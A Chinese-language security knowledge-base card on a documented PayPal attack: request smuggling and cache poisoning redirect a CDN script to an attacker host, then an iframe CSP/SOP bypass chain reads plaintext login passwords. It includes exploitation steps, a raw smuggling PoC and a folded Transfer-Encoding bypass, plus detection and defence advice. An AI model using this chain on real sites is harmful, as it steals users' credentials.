---
id: web-generic-cache-poisoning-smuggling-js-hijack-csp-iframe-password-theft
title: 请求走私缓存投毒劫持 CDN JS 后的 CSP/SOP 绕过：登录页 CSP 拦截→无 CSP 的动态 iframe 加载毒 JS→跳同源无 CSP 页使 iframe 与父页同源，窃取登录明文密码
type: scenario
domain: web
path: web/generic/cache-poisoning
technique: request-smuggling-cache-poisoning-js-hijack-csp-iframe-bypass
tags:
- http-smuggling
- cache-poisoning
- csp-bypass
- iframe
- same-origin-policy
- javascript-hijack
- credential-theft
- transfer-encoding
- http1
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1285
  verified_at: '2026-12-15T04:32:02+08:00'
  notes: 已对照原文及全部图片核对：CSP/SOP 三段绕过链、PoC 报文与折行 TE 绕过均与原文一致；未在本机复现
url: /docs/web/generic/cache-poisoning/web-generic-cache-poisoning-smuggling-js-hijack-csp-iframe-password-theft/
draft: false
kb_aliases:
- 缓存投毒劫持 JS 绕过 CSP 窃取明文密码
- smuggling cache poisoning CSP bypass iframe
- 无 CSP iframe 绕过 script-src
- 同源无 CSP 页绕过 SOP 读父页
- PayPal 登录页 JS 缓存投毒
---

## 一句话结论

用请求走私 + 缓存投毒把 CDN 上一个被登录页引用的 JS 文件（`c.paypal.com/webstatic/r/fb/fb-all-prod.pp2.min.js`）的响应改成 302 指向攻击者域，全站加载该 JS 的页面都会执行攻击者脚本；登录页有 `script-src` CSP 拦截时，改打其动态 iframe 加载的同域无 CSP 子页；再用脚本把该 iframe 重定向到与父页同源、无 CSP 且同样引用被毒 JS 的页面，iframe 中的攻击者脚本即与父页同源，可读取父页登录表单里用户输入的明文密码。

## 原理

- 走私 + 缓存投毒：攻击者把一条带攻击者 Host 的请求走私到后端连接（`POST /webstatic/r/fb/fb-all-prod.pp2.min.js` 外层 + `0` 块 + `GET /webstatic HTTP/1.1` + 攻击者 Host），后端对带攻击者 Host 的请求生成 302 到攻击者域；前端按"下一个请求"的 URL（即该 JS 文件 URL）缓存这个 302。此后任何页面加载该 JS 都会被重定向到攻击者域，攻击者返回的任意 JS 在受害者页面的源内执行。
- 第一层障碍（CSP）：登录页有 `script-src` CSP，拦截了该 JS 被替换后的执行。
- 第二层绕过（无 CSP 的 iframe）：登录页在动态生成的 iframe 里加载 `c.paypal.com` 上的子页；该子页没有 CSP，且同样引用被投毒的 JS 文件，攻击者于是完全控制 iframe 内容。但 iframe 源是 `c.paypal.com`、父页是 `paypal.com`，同源策略（SOP）阻止 iframe 脚本读取父页密码框。
- 第三层绕过（同源无 CSP 页）：找到一个与父页同源（`paypal.com`）、不使用 CSP、且同样引用被投毒 JS 的页面（案例为 `paypal.com/us/gifts`）。用 iframe 里已运行的攻击者 JS 把 iframe 重定向到该页面，该页面再次加载被投毒的 JS（第三次触发），脚本运行在 `paypal.com` 源内且位于 iframe 中，与父页 `paypal.com/signin` 同源，于是可访问父页 DOM，读取用户正在输入的明文密码。
- 为什么成立：CSP 只保护声明了策略的文档，同源站只要有页面没配 CSP、或同源 iframe 能导航到无 CSP 的同源页面，攻击者 JS 就能在那个源内运行；SOP 的边界是"源"，iframe 导航回父页同源后边界消失。走私 + 缓存投毒提供的是"在 CDN 源上执行任意 JS"的入口。
- 缓解被绕过：PayPal 先在 Akamai 上拒绝含 `Transfer-Encoding: chunked` 的请求；攻击者改用折行 TE 头（`Transfer-Encoding:` 换行 ` chunked`）让 Akamai 识别不到该头，再次投毒成功——基于头值的缓解可被解析差异绕过。

## 触发条件

- 存在请求走私原语（本例 CL.TE/TE 混淆），且前端/缓存按请求 URL 缓存响应（能缓存静态 JS）。
- 站点从第三方/静态域加载 JS，被加载的 JS 可被缓存投毒后由页面引用。
- 目标页有 CSP 拦截 script 时：页面内存在无 CSP 的动态 iframe，加载同域且引用同一被投毒 JS 的子页。
- 存在与父页同源、无 CSP、且引用被投毒 JS 的页面，可被 iframe 导航过去。
- 攻击者能托管返回 JS 的攻击者域，并使 302 响应被缓存到 JS URL。
- 案例针对 Safari/IE 登录者（这些浏览器的 iframe/同源行为使该跳转链生效）。

## 利用步骤

1. 确认目标站引用某个 CDN 域加载的 JS（如 `c.paypal.com/webstatic/r/fb/fb-all-prod.pp2.min.js`），且该 JS URL 可被前端缓存。
2. 用走私 + 缓存投毒把该 JS 的响应改成 302 到攻击者域：外层 `POST /webstatic/r/fb/fb-all-prod.pp2.min.js` 带 CL 与 `Transfer-Encoding: chunked`，正文 `0` 块后放 `GET /webstatic HTTP/1.1` + 攻击者 `Host` + 占位头，让后端按攻击者 Host 生成 302 并被前端缓存到该 JS URL。
3. 观察登录页是否执行攻击者 JS；若被 `script-src` CSP 拦截，查看页面动态创建的 iframe 指向的同域子页（`c.paypal.com` 上无 CSP），确认它同样引用该 JS，iframe 内容可控。
4. 找与父页同源（`paypal.com`）、无 CSP 且引用被投毒 JS 的页面（如 `/us/gifts`）；用 iframe 中的 JS 把 iframe 重定向到该页面，触发第三次加载被投毒 JS。
5. 此时 iframe 脚本与父页同源，读取父页密码输入框（或记录用户输入），外带明文密码。
6. 若前端新增了"拒绝 `Transfer-Encoding: chunked` 请求"的缓解，改用折行 TE 头（`Transfer-Encoding:` 换行后 ` chunked`）作为外层混淆，使前端看不到 TE 头，绕过缓解后重复投毒。

## PoC

```http
POST /webstatic/r/fb/fb-all-prod.pp2.min.js HTTP/1.1
Host: c.paypal.com
Content-Length: 61
Transfer-Encoding: chunked

0

GET /webstatic HTTP/1.1
Host: skeletonscribe.net
X: XGET /webstatic/r/fb/fb-all-prod.pp2.min.js HTTP/1.1
Host: c.paypal.com
Connection: close
```

预期：前端把带攻击者 `Host` 的 302（`Location: http://skeletonscribe.net/...`）缓存到 `/webstatic/r/fb/fb-all-prod.pp2.min.js` 这个 URL，之后该 JS 的请求都返回 302 到攻击者域。

绕过"拒绝 chunked TE"缓解的头混淆：

```http
Transfer-Encoding:
 chunked
```

说明：以上为案例报文的结构化整理，`Content-Length: 61` 需按实际字节校准，攻击者域为占位示例；PoC 未在本机执行，仅用于授权测试。

## 变体与关联

- 关联：[[web-generic-cache-poisoning-smuggling-redirect-static-asset]]（同原语的通用 301 缓存投毒劫持 JS；本卡是它在"登录页有 CSP"下的 CSP/SOP 三段绕过升级）、[[web-generic-http-smuggling-te-te-obfuscated-transfer-encoding]]（折行 TE 头属 TE 混淆）、[[web-generic-http-smuggling-reflected-xss-delivery]]、[[web-generic-cache-poisoning-unkeyed-header-cookie-xss]]。
- 变体：无 CSP 的 iframe 子页可控时，若父页不敏感可停留在 iframe 内做钓鱼/键盘记录；同源无 CSP 页也可换成同源的 JSONP/回调页或其它引用同一 JS 的页面。
- 变体：若站点没有 CSP，缓存投毒 JS 即可在原页面直接执行，不需要 iframe 链。
- 边界：全部页面统一带 CSP 且无可导航的同源无 CSP 页、前端不缓存静态 JS、或前端拒绝畸形/折行 TE 时，链不成立。

## 检测与防御

- 检测：静态 JS URL 返回 302/异常 Location；同一连接多请求/响应错位；页面出现未预期的 iframe 导航；CSP 报告（Report-Only）出现被拦脚本；CDN 日志中出现带异常 Host/重复 TE/折行 TE 的请求。
- 防御：前后端统一解析、拒绝 CL+TE 并存与畸形/折行 TE 头；前端到后端禁用连接复用；登录与敏感页面统一配置并强制执行 CSP（含 `frame-ancestors`、脚本白名单）；同源所有页面（含第三方子页面）统一 CSP；对 iframe 导航做白名单（sandbox/frame-src）；关键凭据输入避免不受保护的 DOM 明文提交。
- 加固：敏感页面 `Cache-Control: no-store`；iframe 加 `sandbox` 限制导航与脚本；排查同源无 CSP 页面遗留；监控 CDN 静态资源异常重定向。
